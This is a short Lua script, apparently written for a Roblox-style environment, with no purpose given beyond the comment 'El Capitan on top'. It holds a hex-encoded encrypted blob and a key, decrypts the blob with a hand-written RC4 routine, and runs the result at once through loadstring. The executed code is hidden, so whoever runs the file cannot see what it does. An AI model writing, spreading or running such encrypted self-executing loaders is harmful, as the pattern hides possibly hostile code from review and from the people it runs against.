--[[ ⚓ El Capitan on top ]]
local k="1e241b1a25090893d77e7d64aa44dd6b88fe4921503fa05dfcbc11307effbc8c"
local d="278abd2f07f94965788161582ce39f4883ec6e719942d455bb611c5694ca8d7844382d9d4ad1ab8b75aba3d372c4cec3d91cf8a355da6ea8f7bf302b970903948bafdb362b66528246379fe6feb0f371a5a31c4140c51c9ecb86fd185cc961d64ba8c94ade15752d34a6b749c74a984a4e9871ad7d1b8ed1a54b6aab9058229a217473c2cffdb1328932e281ef552452bcffa4fecc8b8d7317cdf0b00bdbfcc75971a359b4dc535737187d6fc2667feab54a97c5be190fc4ecffdc60726f19fb598ac6b9663f1545f9dee6191e9855a3f2031918bd891bcf3a30bc8bdd3b430f67ea2721806f5a833bf93d670272ad73c231ca64a588e76b99e0569e10f5dd248f479021b0022d4a804aaa42cebf0622a1a13db26406dcb3df00799c2acec720d909198c6c81d60196972c545cefc7aa573c407787db682432a8bd168844e4770711f9655e8f72f1754f613dc349062c27f84549b5d42d515da82a52b7d3"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
